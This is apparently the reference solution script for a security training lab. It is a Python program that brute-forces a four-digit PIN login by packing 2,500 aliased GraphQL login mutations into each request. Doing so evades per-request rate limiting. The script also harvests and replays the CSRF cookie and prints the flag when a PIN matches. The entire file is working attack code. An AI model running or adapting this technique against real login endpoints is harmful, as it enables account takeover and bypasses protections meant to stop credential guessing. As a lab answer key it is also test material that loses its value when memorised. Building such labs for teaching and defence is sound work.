#!/usr/bin/env python3
"""Reference exploit for lab 13 (PIN).

Usage: python solve.py http://127.0.0.1:<port>

The account login is a 4-digit PIN. The server rate limits requests per minute, but one GraphQL
request can carry many aliased login mutations, so a handful of requests cover the whole 0000-9999
space. Standard library only. Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import sys
import urllib.error
import urllib.request

BATCH = 2500  # aliased login mutations per request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    # Any request to the GraphQL view sets the CSRF cookie that the POST then echoes in a header.
    try:
        opener.open(urllib.request.Request(f"{base}/graphql", headers={"Accept": "text/html"}),
                    timeout=10)
    except urllib.error.HTTPError:
        pass
    csrf = next((c.value for c in jar if c.name == "pin_csrf"), "")

    for start in range(0, 10000, BATCH):
        aliases = "\n".join(
            f'p{n:04d}: login(pin: "{n:04d}") {{ ok flag }}' for n in range(start, start + BATCH)
        )
        query = "mutation {\n" + aliases + "\n}"
        request = urllib.request.Request(
            f"{base}/graphql",
            data=json.dumps({"query": query}).encode(),
            headers={"Content-Type": "application/json", "Accept": "application/json",
                     "X-CSRFToken": csrf},
        )
        body = opener.open(request, timeout=30).read().decode()
        data = (json.loads(body) or {}).get("data") or {}
        for result in data.values():
            if result and result.get("flag"):
                print(json.dumps({"main": result["flag"]}))
                return

    sys.exit("no PIN matched; the flag was not returned")


if __name__ == "__main__":
    main()
